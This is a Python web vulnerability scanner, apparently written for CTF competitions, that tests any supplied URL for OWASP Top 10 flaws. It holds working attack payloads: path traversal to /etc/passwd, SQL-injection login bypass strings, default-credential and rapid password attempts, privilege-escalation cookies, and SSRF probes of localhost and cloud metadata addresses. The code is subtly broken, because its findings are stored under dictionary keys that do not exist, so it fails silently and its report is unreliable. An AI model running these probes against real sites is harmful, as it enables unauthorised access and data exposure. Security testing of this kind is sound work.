#!/usr/bin/env python3
"""
OWASP Top 10 CTF Scanner
Automated vulnerability detection tool for CTF competitions
Author: Kandeel
Usage: python3 owasp_scanner.py -u https://target.com
"""

import requests
import argparse
import time
import re
import json
from urllib.parse import urljoin, urlparse, parse_qs
from colorama import Fore, Style, init
from bs4 import BeautifulSoup
import warnings
warnings.filterwarnings('ignore')

# Initialize colorama
init(autoreset=True)

class OWASPScanner:
    def __init__(self, url, session_cookie=None):
        self.base_url = url
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36'
        })
        if session_cookie:
            self.session.cookies.update({'session': session_cookie})
        
        self.results = {
            'A01_Broken_Access_Control': [],
            'A03_Injection': [],
            'A07_Auth_Failures': [],
            'A05_Security_Misconfig': [],
            'A10_SSRF': [],
            'A02_Crypto_Failures': [],
            'A06_Vulnerable_Components': [],
        }
    
    def print_banner(self):
        banner = f"""
{Fore.CYAN}╔══════════════════════════════════════════════════════════╗
║           OWASP TOP 10 CTF SCANNER v1.0                  ║
║              Automated Vulnerability Detector             ║
╚══════════════════════════════════════════════════════════╝{Style.RESET_ALL}

{Fore.YELLOW}[*] Target: {self.base_url}
[*] Starting comprehensive scan...
{Style.RESET_ALL}
"""
        print(banner)
    
    def print_section(self, title):
        print(f"\n{Fore.CYAN}{'='*60}")
        print(f"  {title}")
        print(f"{'='*60}{Style.RESET_ALL}\n")
    
    def print_vuln(self, severity, vuln_type, details):
        colors = {
            'CRITICAL': Fore.RED,
            'HIGH': Fore.MAGENTA,
            'MEDIUM': Fore.YELLOW,
            'LOW': Fore.CYAN,
            'INFO': Fore.WHITE
        }
        color = colors.get(severity, Fore.WHITE)
        print(f"{color}[{severity}] {vuln_type}")
        print(f"  └─> {details}{Style.RESET_ALL}")
        
        # Store result
        category = vuln_type.split(':')[0].replace(' ', '_')
        self.results[category].append({
            'severity': severity,
            'type': vuln_type,
            'details': details
        })
    
    # ========== A01: BROKEN ACCESS CONTROL ==========
    def test_broken_access_control(self):
        self.print_section("A01: BROKEN ACCESS CONTROL")
        
        # Test 1: Hidden admin paths
        print(f"{Fore.YELLOW}[*] Testing for hidden admin paths...{Style.RESET_ALL}")
        admin_paths = [
            '/admin', '/administrator', '/admin.php', '/admin.html',
            '/panel', '/dashboard', '/console', '/management',
            '/api/admin', '/api/v1/admin', '/user/admin'
        ]
        
        for path in admin_paths:
            try:
                url = urljoin(self.base_url, path)
                resp = self.session.get(url, timeout=5)
                if resp.status_code == 200:
                    self.print_vuln('HIGH', 'A01: Exposed Admin Panel', 
                                   f'Accessible at: {url}')
                elif resp.status_code == 403:
                    self.print_vuln('MEDIUM', 'A01: Admin Panel Found (Forbidden)', 
                                   f'Exists but forbidden: {url}')
            except:
                pass
        
        # Test 2: IDOR in URL parameters
        print(f"\n{Fore.YELLOW}[*] Testing for IDOR vulnerabilities...{Style.RESET_ALL}")
        try:
            resp = self.session.get(self.base_url, timeout=5)
            soup = BeautifulSoup(resp.text, 'html.parser')
            
            # Find all links with ID parameters
            links = soup.find_all('a', href=True)
            id_patterns = [r'[?&]id=(\d+)', r'[?&]user_id=(\d+)', r'/user/(\d+)', r'/profile/(\d+)']
            
            for link in links:
                href = link['href']
                full_url = urljoin(self.base_url, href)
                
                for pattern in id_patterns:
                    match = re.search(pattern, full_url)
                    if match:
                        original_id = match.group(1)
                        
                        # Try ID=1 (likely admin)
                        test_url = re.sub(pattern, lambda m: m.group(0).replace(original_id, '1'), full_url)
                        test_resp = self.session.get(test_url, timeout=5)
                        
                        if test_resp.status_code == 200 and test_resp.text != resp.text:
                            self.print_vuln('CRITICAL', 'A01: IDOR Detected', 
                                           f'Can access other user data: {test_url}')
                        break
        except Exception as e:
            print(f"{Fore.RED}[-] IDOR test error: {e}{Style.RESET_ALL}")
        
        # Test 3: Path Traversal
        print(f"\n{Fore.YELLOW}[*] Testing for path traversal...{Style.RESET_ALL}")
        traversal_payloads = [
            '../../../etc/passwd',
            '....//....//....//etc/passwd',
            '..%2F..%2F..%2Fetc%2Fpasswd',
            '../../config/database.yml',
            '../../../var/www/html/flag.txt'
        ]
        
        # Find file download endpoints
        try:
            resp = self.session.get(self.base_url, timeout=5)
            soup = BeautifulSoup(resp.text, 'html.parser')
            
            for link in soup.find_all('a', href=True):
                if 'download' in link['href'].lower() or 'file' in link['href'].lower():
                    base_download_url = urljoin(self.base_url, link['href'])
                    
                    for payload in traversal_payloads:
                        if '?' in base_download_url:
                            test_url = re.sub(r'=([^&]+)', f'={payload}', base_download_url)
                        else:
                            test_url = base_download_url + '?file=' + payload
                        
                        test_resp = self.session.get(test_url, timeout=5)
                        
                        if 'root:' in test_resp.text or 'password' in test_resp.text:
                            self.print_vuln('CRITICAL', 'A01: Path Traversal', 
                                           f'File disclosure at: {test_url}')
                            break
        except:
            pass
        
        # Test 4: Cookie/Parameter Tampering
        print(f"\n{Fore.YELLOW}[*] Testing for privilege escalation via cookies...{Style.RESET_ALL}")
        dangerous_cookies = ['admin', 'role', 'isAdmin', 'access', 'privilege', 'user_type']
        
        for cookie_name in dangerous_cookies:
            # Try setting privileged values
            test_values = ['true', '1', 'admin', 'administrator', '99']
            for value in test_values:
                self.session.cookies.set(cookie_name, value)
                try:
                    resp = self.session.get(self.base_url, timeout=5)
                    if 'admin' in resp.text.lower() or 'dashboard' in resp.text.lower():
                        self.print_vuln('HIGH', 'A01: Cookie-Based Privilege Escalation', 
                                       f'Setting {cookie_name}={value} grants admin access')
                        break
                except:
                    pass
                finally:
                    self.session.cookies.clear()
    
    # ========== A03: INJECTION (SQL) ==========
    def test_sql_injection(self):
        self.print_section("A03: SQL INJECTION")
        
        # SQL error patterns
        sql_errors = [
            r'SQL syntax.*MySQL',
            r'Warning.*mysql_.*',
            r'MySQLSyntaxErrorException',
            r'valid MySQL result',
            r'PostgreSQL.*ERROR',
            r'Warning.*pg_.*',
            r'valid PostgreSQL result',
            r'SQLite.*error',
            r'SQLite3::',
            r'SQLITE_ERROR',
            r'ORA-[0-9][0-9][0-9][0-9]',
            r'Microsoft SQL Native Client error',
            r'ODBC SQL Server Driver',
            r'SQLServer JDBC Driver',
        ]
        
        # Test payloads
        sqli_payloads = [
            "'",
            "' OR '1'='1",
            "' OR 1=1--",
            "admin'--",
            "' UNION SELECT NULL--",
            "' AND SLEEP(5)--",
            "1' AND '1'='1",
            "1' AND '1'='2",
        ]
        
        print(f"{Fore.YELLOW}[*] Testing for SQL injection in URL parameters...{Style.RESET_ALL}")
        
        try:
            resp = self.session.get(self.base_url, timeout=5)
            parsed = urlparse(self.base_url)
            params = parse_qs(parsed.query)
            
            if params:
                for param_name in params.keys():
                    for payload in sqli_payloads:
                        test_params = params.copy()
                        test_params[param_name] = payload
                        
                        try:
                            test_resp = self.session.get(
                                f"{parsed.scheme}://{parsed.netloc}{parsed.path}",
                                params=test_params,
                                timeout=10
                            )
                            
                            # Check for SQL errors
                            for error_pattern in sql_errors:
                                if re.search(error_pattern, test_resp.text, re.IGNORECASE):
                                    self.print_vuln('CRITICAL', 'A03: SQL Injection (Error-Based)', 
                                                   f'Parameter: {param_name}, Payload: {payload}')
                                    return  # Found one, that's enough
                            
                            # Check for time-based
                            if 'SLEEP' in payload:
                                if test_resp.elapsed.total_seconds() > 5:
                                    self.print_vuln('CRITICAL', 'A03: SQL Injection (Time-Based)', 
                                                   f'Parameter: {param_name}, Payload: {payload}')
                                    return
                            
                            # Check for boolean-based
                            if "1'='1" in payload or "1'='2" in payload:
                                if len(test_resp.text) != len(resp.text):
                                    self.print_vuln('HIGH', 'A03: SQL Injection (Boolean-Based)', 
                                                   f'Parameter: {param_name} shows different responses')
                                    return
                        except requests.Timeout:
                            if 'SLEEP' in payload:
                                self.print_vuln('CRITICAL', 'A03: SQL Injection (Time-Based)', 
                                               f'Parameter: {param_name} causes timeout')
                                return
                        except:
                            pass
        except Exception as e:
            print(f"{Fore.RED}[-] SQL injection test error: {e}{Style.RESET_ALL}")
        
        # Test login forms
        print(f"\n{Fore.YELLOW}[*] Testing for SQL injection in login forms...{Style.RESET_ALL}")
        login_urls = ['/login', '/signin', '/authenticate', '/user/login']
        
        for path in login_urls:
            try:
                url = urljoin(self.base_url, path)
                
                # Try login bypass payloads
                login_payloads = {
                    'username': ["admin'--", "' OR '1'='1", "admin' OR 1=1--"],
                    'password': ["anything", "' OR '1'='1", "password"]
                }
                
                for user_payload in login_payloads['username']:
                    data = {'username': user_payload, 'password': 'test'}
                    
                    resp = self.session.post(url, data=data, timeout=5)
                    
                    # Check if login succeeded
                    if resp.status_code == 302 or 'dashboard' in resp.text.lower() or 'welcome' in resp.text.lower():
                        self.print_vuln('CRITICAL', 'A03: SQL Injection (Login Bypass)', 
                                       f'Bypassed login at {url} with: {user_payload}')
                        return
                    
                    # Check for SQL errors
                    for error_pattern in sql_errors:
                        if re.search(error_pattern, resp.text, re.IGNORECASE):
                            self.print_vuln('HIGH', 'A03: SQL Injection in Login Form', 
                                           f'SQL error at {url} with payload: {user_payload}')
                            return
            except:
                pass
    
    # ========== A07: AUTHENTICATION FAILURES ==========
    def test_auth_failures(self):
        self.print_section("A07: AUTHENTICATION FAILURES")
        
        # Test 1: Default credentials
        print(f"{Fore.YELLOW}[*] Testing default credentials...{Style.RESET_ALL}")
        default_creds = [
            ('admin', 'admin'),
            ('admin', 'password'),
            ('administrator', 'administrator'),
            ('root', 'root'),
            ('admin', '123456'),
            ('admin', 'admin123'),
            ('guest', 'guest'),
            ('test', 'test'),
        ]
        
        login_paths = ['/login', '/signin', '/admin/login', '/authenticate']
        
        for path in login_paths:
            url = urljoin(self.base_url, path)
            try:
                # Check if login page exists
                resp = self.session.get(url, timeout=5)
                if resp.status_code == 200:
                    for username, password in default_creds:
                        data = {'username': username, 'password': password}
                        
                        login_resp = self.session.post(url, data=data, timeout=5)
                        
                        # Check for successful login
                        if (login_resp.status_code == 302 or 
                            'dashboard' in login_resp.text.lower() or 
                            'welcome' in login_resp.text.lower() or
                            'logout' in login_resp.text.lower()):
                            
                            self.print_vuln('CRITICAL', 'A07: Default Credentials', 
                                           f'Login successful at {url} with {username}:{password}')
                            return
            except:
                pass
        
        # Test 2: No rate limiting (brute force possible)
        print(f"\n{Fore.YELLOW}[*] Testing for brute force protection...{Style.RESET_ALL}")
        for path in login_paths:
            url = urljoin(self.base_url, path)
            try:
                resp = self.session.get(url, timeout=5)
                if resp.status_code == 200:
                    # Try 10 wrong passwords quickly
                    for i in range(10):
                        data = {'username': 'admin', 'password': f'wrongpass{i}'}
                        self.session.post(url, data=data, timeout=5)
                    
                    # Try one more - if it still works, no rate limiting
                    final_resp = self.session.post(url, data={'username': 'admin', 'password': 'test'}, timeout=5)
                    if final_resp.status_code == 200 and 'locked' not in final_resp.text.lower():
                        self.print_vuln('MEDIUM', 'A07: No Brute Force Protection', 
                                       f'No rate limiting detected at {url}')
                    break
            except:
                pass
        
        # Test 3: JWT vulnerabilities
        print(f"\n{Fore.YELLOW}[*] Checking for JWT tokens...{Style.RESET_ALL}")
        for cookie_name, cookie_value in self.session.cookies.items():
            # Check if it looks like a JWT
            if cookie_value.count('.') == 2:
                parts = cookie_value.split('.')
                try:
                    import base64
                    # Decode header
                    header = base64.urlsafe_b64decode(parts[0] + '==').decode('utf-8')
                    payload = base64.urlsafe_b64decode(parts[1] + '==').decode('utf-8')
                    
                    self.print_vuln('INFO', 'A07: JWT Token Found', 
                                   f'Cookie: {cookie_name}, Header: {header}, Payload: {payload}')
                    
                    # Check if algorithm is none
                    if '"alg":"none"' in header.lower() or '"alg":"None"' in header:
                        self.print_vuln('HIGH', 'A07: JWT with Algorithm None', 
                                       f'JWT accepts "none" algorithm')
                except:
                    pass
    
    # ========== A05: SECURITY MISCONFIGURATION ==========
    def test_security_misconfig(self):
        self.print_section("A05: SECURITY MISCONFIGURATION")
        
        # Test 1: Directory listing
        print(f"{Fore.YELLOW}[*] Checking for directory listing...{Style.RESET_ALL}")
        common_dirs = ['/uploads', '/files', '/images', '/assets', '/backup', '/tmp']
        
        for directory in common_dirs:
            try:
                url = urljoin(self.base_url, directory)
                resp = self.session.get(url, timeout=5)
                
                if 'Index of' in resp.text or '<title>Index of' in resp.text:
                    self.print_vuln('MEDIUM', 'A05: Directory Listing Enabled', 
                                   f'Directory listing at: {url}')
            except:
                pass
        
        # Test 2: Exposed config files
        print(f"\n{Fore.YELLOW}[*] Checking for exposed configuration files...{Style.RESET_ALL}")
        config_files = [
            '/.env',
            '/config.php',
            '/configuration.php',
            '/.git/config',
            '/web.config',
            '/phpinfo.php',
            '/info.php',
            '/.htaccess',
            '/robots.txt',
            '/.DS_Store',
            '/backup.sql',
            '/database.yml',
        ]
        
        for config_file in config_files:
            try:
                url = urljoin(self.base_url, config_file)
                resp = self.session.get(url, timeout=5)
                
                if resp.status_code == 200:
                    # Check for sensitive content
                    sensitive_keywords = ['password', 'secret', 'api_key', 'database', 'DB_PASS']
                    if any(keyword.lower() in resp.text.lower() for keyword in sensitive_keywords):
                        self.print_vuln('CRITICAL', 'A05: Exposed Sensitive Configuration', 
                                       f'Sensitive data exposed at: {url}')
                    else:
                        self.print_vuln('MEDIUM', 'A05: Exposed Configuration File', 
                                       f'Config file accessible: {url}')
            except:
                pass
        
        # Test 3: Error messages revealing info
        print(f"\n{Fore.YELLOW}[*] Testing for verbose error messages...{Style.RESET_ALL}")
        try:
            # Request non-existent page
            resp = self.session.get(urljoin(self.base_url, '/nonexistent123'), timeout=5)
            
            info_patterns = [
                r'Apache/[\d.]+',
                r'nginx/[\d.]+',
                r'PHP/[\d.]+',
                r'Microsoft-IIS/[\d.]+',
                r'Stack trace:',
                r'File.*line \d+',
                r'/var/www/',
                r'/home/\w+/',
            ]
            
            for pattern in info_patterns:
                if re.search(pattern, resp.text):
                    self.print_vuln('LOW', 'A05: Verbose Error Messages', 
                                   f'Error page reveals system information')
                    break
        except:
            pass
        
        # Test 4: HTTP security headers
        print(f"\n{Fore.YELLOW}[*] Checking HTTP security headers...{Style.RESET_ALL}")
        try:
            resp = self.session.get(self.base_url, timeout=5)
            
            security_headers = {
                'X-Frame-Options': 'Clickjacking protection',
                'X-Content-Type-Options': 'MIME sniffing protection',
                'Strict-Transport-Security': 'HSTS',
                'Content-Security-Policy': 'CSP',
                'X-XSS-Protection': 'XSS protection',
            }
            
            missing_headers = []
            for header, description in security_headers.items():
                if header not in resp.headers:
                    missing_headers.append(f"{header} ({description})")
            
            if missing_headers:
                self.print_vuln('LOW', 'A05: Missing Security Headers', 
                               f'Missing: {", ".join(missing_headers)}')
        except:
            pass
    
    # ========== A10: SSRF ==========
    def test_ssrf(self):
        self.print_section("A10: SERVER-SIDE REQUEST FORGERY (SSRF)")
        
        print(f"{Fore.YELLOW}[*] Testing for SSRF vulnerabilities...{Style.RESET_ALL}")
        
        # SSRF payloads
        ssrf_payloads = [
            'http://localhost',
            'http://127.0.0.1',
            'http://0.0.0.0',
            'http://[::1]',
            'http://169.254.169.254/latest/meta-data/',  # AWS metadata
            'file:///etc/passwd',
        ]
        
        try:
            resp = self.session.get(self.base_url, timeout=5)
            soup = BeautifulSoup(resp.text, 'html.parser')
            
            # Look for URL parameters
            for link in soup.find_all('a', href=True):
                href = link['href']
                if 'url=' in href.lower() or 'redirect=' in href.lower() or 'link=' in href.lower():
                    for payload in ssrf_payloads:
                        test_url = re.sub(r'(url|redirect|link)=([^&]+)', f'\\1={payload}', href, flags=re.IGNORECASE)
                        full_url = urljoin(self.base_url, test_url)
                        
                        try:
                            test_resp = self.session.get(full_url, timeout=5)
                            
                            # Check for signs of SSRF
                            if 'root:' in test_resp.text or 'localhost' in test_resp.text or 'ami-' in test_resp.text:
                                self.print_vuln('CRITICAL', 'A10: SSRF Detected', 
                                               f'Internal resource accessible via: {full_url}')
                                return
                        except:
                            pass
        except:
            pass
    
    # ========== A02: CRYPTOGRAPHIC FAILURES ==========
    def test_crypto_failures(self):
        self.print_section("A02: CRYPTOGRAPHIC FAILURES")
        
        print(f"{Fore.YELLOW}[*] Checking for cryptographic weaknesses...{Style.RESET_ALL}")
        
        # Test 1: Insecure HTTP
        if self.base_url.startswith('http://'):
            self.print_vuln('MEDIUM', 'A02: Insecure HTTP', 
                           'Site uses HTTP instead of HTTPS')
        
        # Test 2: Weak SSL/TLS
        if self.base_url.startswith('https://'):
            try:
                import ssl
                import socket
                
                hostname = urlparse(self.base_url).netloc
                context = ssl.create_default_context()
                
                with socket.create_connection((hostname, 443)) as sock:
                    with context.wrap_socket(sock, server_hostname=hostname) as ssock:
                        version = ssock.version()
                        
                        if version in ['TLSv1', 'TLSv1.1', 'SSLv2', 'SSLv3']:
                            self.print_vuln('HIGH', 'A02: Weak TLS Version', 
                                           f'Using outdated protocol: {version}')
            except:
                pass
        
        # Test 3: Passwords in URLs or cookies
        try:
            resp = self.session.get(self.base_url, timeout=5)
            
            if 'password' in resp.url.lower():
                self.print_vuln('HIGH', 'A02: Password in URL', 
                               'Password parameter visible in URL')
            
            # Check cookies for sensitive data
            for cookie_name, cookie_value in self.session.cookies.items():
                if any(keyword in cookie_name.lower() for keyword in ['password', 'secret', 'key']):
                    self.print_vuln('HIGH', 'A02: Sensitive Data in Cookie', 
                                   f'Cookie "{cookie_name}" may contain sensitive data')
        except:
            pass
    
    # ========== A06: VULNERABLE COMPONENTS ==========
    def test_vulnerable_components(self):
        self.print_section("A06: VULNERABLE & OUTDATED COMPONENTS")
        
        print(f"{Fore.YELLOW}[*] Detecting software versions...{Style.RESET_ALL}")
        
        try:
            resp = self.session.get(self.base_url, timeout=5)
            
            # Check server header
            if 'Server' in resp.headers:
                server = resp.headers['Server']
                self.print_vuln('INFO', 'A06: Server Version Disclosed', 
                               f'Server: {server}')
            
            # Check X-Powered-By
            if 'X-Powered-By' in resp.headers:
                powered_by = resp.headers['X-Powered-By']
                self.print_vuln('INFO', 'A06: Technology Disclosed', 
                               f'X-Powered-By: {powered_by}')
            
            # Look for common vulnerable libraries in HTML
            vulnerable_patterns = {
                r'jquery[/-](1\.[0-9]\.[0-9]|2\.[0-2]\.[0-9])': 'jQuery (potential XSS)',
                r'bootstrap[/-](2\.[0-9]\.[0-9]|3\.[0-3]\.[0-9])': 'Bootstrap (known issues)',
                r'angular[/-](1\.[0-5]\.[0-9])': 'AngularJS (old version)',
            }
            
            for pattern, description in vulnerable_patterns.items():
                if re.search(pattern, resp.text, re.IGNORECASE):
                    self.print_vuln('MEDIUM', 'A06: Outdated JavaScript Library', 
                                   f'Detected: {description}')
        except:
            pass
    
    # ========== GENERATE REPORT ==========
    def generate_report(self):
        self.print_section("SCAN SUMMARY")
        
        total_vulns = sum(len(vulns) for vulns in self.results.values())
        
        if total_vulns == 0:
            print(f"{Fore.GREEN}[✓] No obvious vulnerabilities found!")
            print(f"[*] This doesn't mean the site is secure - try manual testing{Style.RESET_ALL}")
        else:
            print(f"{Fore.RED}[!] Found {total_vulns} potential vulnerabilities:\n{Style.RESET_ALL}")
            
            severity_counts = {'CRITICAL': 0, 'HIGH': 0, 'MEDIUM': 0, 'LOW': 0, 'INFO': 0}
            
            for category, vulns in self.results.items():
                if vulns:
                    print(f"{Fore.CYAN}{category.replace('_', ' ')}:{Style.RESET_ALL}")
                    for vuln in vulns:
                        severity_counts[vuln['severity']] += 1
                        print(f"  • [{vuln['severity']}] {vuln['type']}")
            
            print(f"\n{Fore.YELLOW}Severity Breakdown:{Style.RESET_ALL}")
            print(f"  CRITICAL: {severity_counts['CRITICAL']}")
            print(f"  HIGH:     {severity_counts['HIGH']}")
            print(f"  MEDIUM:   {severity_counts['MEDIUM']}")
            print(f"  LOW:      {severity_counts['LOW']}")
            print(f"  INFO:     {severity_counts['INFO']}")
        
        # Save to JSON
        output_file = 'scan_results.json'
        with open(output_file, 'w') as f:
            json.dump(self.results, f, indent=2)
        
        print(f"\n{Fore.GREEN}[✓] Full report saved to: {output_file}{Style.RESET_ALL}")
    
    # ========== MAIN SCAN ==========
    def run_full_scan(self):
        self.print_banner()
        
        try:
            self.test_broken_access_control()
            self.test_sql_injection()
            self.test_auth_failures()
            self.test_security_misconfig()
            self.test_ssrf()
            self.test_crypto_failures()
            self.test_vulnerable_components()
        except KeyboardInterrupt:
            print(f"\n{Fore.YELLOW}[!] Scan interrupted by user{Style.RESET_ALL}")
        except Exception as e:
            print(f"\n{Fore.RED}[!] Scan error: {e}{Style.RESET_ALL}")
        finally:
            self.generate_report()

# ========== MAIN ==========
def main():
    parser = argparse.ArgumentParser(
        description='OWASP Top 10 CTF Scanner - Automated vulnerability detection',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  python3 owasp_scanner.py -u https://target.com
  python3 owasp_scanner.py -u http://192.168.1.100 -c "session=abc123"
  python3 owasp_scanner.py -u https://ctf.hackthebox.eu -c "token=xyz789"
        '''
    )
    
    parser.add_argument('-u', '--url', required=True, help='Target URL (e.g., https://target.com)')
    parser.add_argument('-c', '--cookie', help='Session cookie value (optional)')
    
    args = parser.parse_args()
    
    # Validate URL
    if not args.url.startswith(('http://', 'https://')):
        print(f"{Fore.RED}[!] URL must start with http:// or https://{Style.RESET_ALL}")
        return
    
    scanner = OWASPScanner(args.url, args.cookie)
    scanner.run_full_scan()

if __name__ == '__main__':
    main()
